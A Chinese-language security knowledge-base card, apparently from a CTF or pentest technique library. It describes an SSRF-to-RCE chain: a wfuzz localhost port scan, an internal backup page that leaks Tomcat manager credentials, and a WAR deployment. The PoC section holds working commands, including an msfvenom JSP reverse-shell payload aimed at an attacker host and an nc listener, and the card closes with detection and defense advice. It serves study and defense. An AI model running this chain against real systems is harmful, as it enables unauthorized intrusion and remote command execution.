---
id: web-generic-ssrf-localhost-port-scan-internal-backup-tomcat-cred-war-rce
title: SSRF 代理扫描 localhost 端口发现内网备份页泄露 Tomcat manager 凭据：wfuzz 端口扫描 + WAR 部署 getshell
type: scenario
domain: web
path: web/generic/ssrf
technique: ssrf-localhost-port-scan-internal-backup-tomcat-cred-war-rce
tags:
- web
- ssrf
- localhost
- port-scan
- wfuzz
- tomcat
- credential-leak
- backup-page
- war-deploy
- getshell
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-15'
updated: '2026-12-16'
verification:
  verified_by: V1317
  verified_at: '2026-12-16T01:14:16+08:00'
  notes: 已对照原文全文与10张图片核对：SSRF url.php?path= 参数、wfuzz 扫描 localhost:1-65535 并以 --hl=2 过滤、888 端口 ?doc=backup 泄露 tomcat-users.xml、凭据登录 manager/html 部署 WAR 反连等与原文一致；原文未给 CVE（cve 为空正确）；img/02 与正文不符属原文配图问题，不影响结论；未执行 PoC。
url: /docs/web/generic/ssrf/web-generic-ssrf-localhost-port-scan-internal-backup-tomcat-cred-war-rce/
draft: false
kb_aliases:
- SSRF 内网端口探测
- SSRF localhost 端口扫描
- wfuzz SSRF 端口爆破
- 内网备份页面泄露 Tomcat 凭据
- Tomcat manager 凭据泄露
- Tomcat WAR 部署 getshell
---

## 一句话结论

当 Web 应用存在可请求任意 URL 的服务端抓取点（如 `url.php?path=<URL>`）且不限制回环/内网地址时，可以让服务器替攻击者扫描 `localhost:1-65535`，定位仅内网可达的备份/配置页面（如 888 端口的 `?doc=backup`）读出 `tomcat-users.xml` 中的 manager 账号，再用该凭据登录外部可达的 `/manager/html` 部署 WAR 拿到 shell。

## 原理

- **SSRF 即内网代理**：`url.php?path=` 由服务端发起请求并回显响应，客户端受防火墙/端口暴露面限制访问不到的本机端口，服务端自己都能访问；外部端口扫描只看得到 22/8080/8009/60000 等对外端口，而回环 `localhost` 上还有只监听内网的 888 端口。
- **端口差异识别**：wfuzz 把 `http://localhost:FUZZ` 作为 SSRF 目标，按响应内容区分开放端口；错误响应长度固定（文中为 2 字符的噪声），用 `--hl=2` 过滤掉这类等长响应后，剩下的非固定项就是有实际内容的内网服务。
- **备份页面泄露配置**：内网 888 端口跑着一个提供 `doc` 参数的页面，`?doc=backup` 直接把 Tomcat 的 `tomcat-users.xml` 内容返回；该文件列出带 `manager,manager-gui,admin-gui,manager-script` 角色的明文用户名/口令。
- **凭据复用拿 RCE**：Tomcat Manager 的角色制权限中 `manager-gui`/`manager-script` 可部署应用；用泄露凭据登录对外的 `8080/manager/html`，上传内含 JSP 反向 shell 的 WAR，Tomcat 解包并执行 JSP，即从 SSRF 升级为命令执行。
- **为什么成立**：内网服务常把「只监听本机/内网」当访问控制而不再鉴权，备份页又把敏感配置当普通文档返回；同时对外暴露的 manager 与内网服务共用同一份 `tomcat-users.xml` 凭据，网络隔离被 SSRF 打通后凭据可直接复用。

## 触发条件

- 存在 URL 参数型 SSRF，服务端直接请求用户给出的地址，未拦截回环/内网 IP 与任意端口。
- 本机/内网存在未对外暴露但可访问的服务或页面，且会回显敏感内容（备份页、配置文档、调试接口等）。
- 泄露的凭据（或接口、token）能用于外部可达的同一服务（如 Tomcat Manager）。
- 可对 SSRF 参数批量发包并比较响应（wfuzz/Intruder/脚本）。

## 利用步骤

1. 确认 SSRF：提交 `path=http://<攻击者 HTTP 服务器>:8000`，观察服务端回连并回显响应；也可提交 `http://localhost:60000`，返回 SSRF 自身页面说明回环可达。
2. 试探协议限制：提交 `file:///etc/passwd` 返回 `try harder`，再试 `File`/`FILE` 变体同样被拒，说明对 `file` 关键字做了不区分大小写的黑名单——据此放弃 file 协议，集中在 http 探测。
3. 扫本机端口：`wfuzz -c -z range,1-65535 --hl=2 'http://target:60000/url.php?path=http://localhost:FUZZ'`，先看默认响应（固定 2 字符的噪声），用 `--hl=2` 过滤后得到有内容的端口列表。
4. 逐个访问命中端口（`path=http://localhost:<port>/`），发现 888 端口存在页面，进一步 `path=http://localhost:888/?doc=backup` 读取到 Tomcat `tomcat-users.xml`，拿到带 manager/manager-gui 角色的 `username`/`password`。
5. 用该凭据登录外部可达的 `http://target:8080/manager/html`，用管理台「WAR file to deploy」上传 `msfvenom -p java/jsp_shell_reverse_tcp ... -f war` 生成的 WAR，访问对应 context 触发，本地 `nc -lvnp <port>` 收到 tomcat 用户 shell。

## PoC

```http
# 1) SSRF 入口：path 参数即服务端抓取目标
GET /url.php?path=http://localhost:60000 HTTP/1.1
Host: target:60000

# 2) file 协议被黑名单拦截（大小写变体同样返回 try harder）
GET /url.php?path=file:///etc/passwd HTTP/1.1
Host: target:60000
```

```bash
# 3) wfuzz 对 localhost 1-65535 扫端口，过滤等长短响应
wfuzz -c -z range,1-65535 --hl=2 \
  'http://target:60000/url.php?path=http://localhost:FUZZ'

# 4) 命中内网 888 端口的备份页，读出 tomcat-users.xml
curl -s 'http://target:60000/url.php?path=http://localhost:888/?doc=backup'
# 响应中含：
# <user username="admin" password="<REDACTED>" roles="manager,manager-gui,admin-gui,manager-script"/>

# 5) 凭据登录 manager 并部署 WAR
msfvenom -p java/jsp_shell_reverse_tcp LHOST=<attacker> LPORT=1234 -f war > shell.war
# 在 /manager/html 的 "WAR file to deploy" 上传 shell.war，随后：
nc -lvnp 1234   # 访问 /shell/ 后收到反向 shell
```

## 变体与关联

- 变体：wfuzz 不可用时用 Burp Intruder 端口 payload 或并发脚本；端口范围未知时全量 1-65535 或常见端口表。
- 变体：内网「文档/备份」页面的 `doc=`、`page=`、`file=` 参数若本身存在任意文件读取，可直接读 `tomcat-users.xml`、`server.xml` 而无需该页面回显整份配置。
- 关联：[[web-generic-ssrf-localhost-random-port-range-service-discovery]]（同为「SSRF 扫本机端口 → 内网服务」，但那卡是已知随机端口段定位内部 Flask 文件接口，本卡是 1-65535 全量扫描 + 内网备份页泄露管理凭据）；[[web-java-component-tomcat-manager-basic-weak-auth-war-deploy]]（同一 manager WAR 部署原语，凭据来源为弱口令爆破而非备份泄露）。
- 边界：SSRF 做了域名/协议白名单或拦截回环与私网地址、内网服务需额外认证、泄露凭据无 manager 角色、manager 应用被移除或 `deployWAR` 禁用时失效。

## 检测与防御

- 检测：`path`/`url` 参数出现 `localhost`、`127.0.0.1` 及端口快速变化；同一接口短时间内大量不同端口的抓取请求；内网备份/配置页面的访问日志；`/manager/html` 登录后出现 WAR 上传与 `webapps/` 新目录。
- 防御：SSRF 抓取前解析目标并拒绝回环/私网/链路本地/元数据地址，采用协议与域名白名单；内网备份页与调试接口加认证且不监听 `0.0.0.0`；不要把「仅内网可达」当安全边界；生产环境删除或限制 `/manager`、`/host-manager`。
- 加固：出站请求走统一代理并做 ACL；敏感配置文件（`tomcat-users.xml`）不以文档/备份形式对外提供；manager 账号改强口令并仅绑定内网来源。
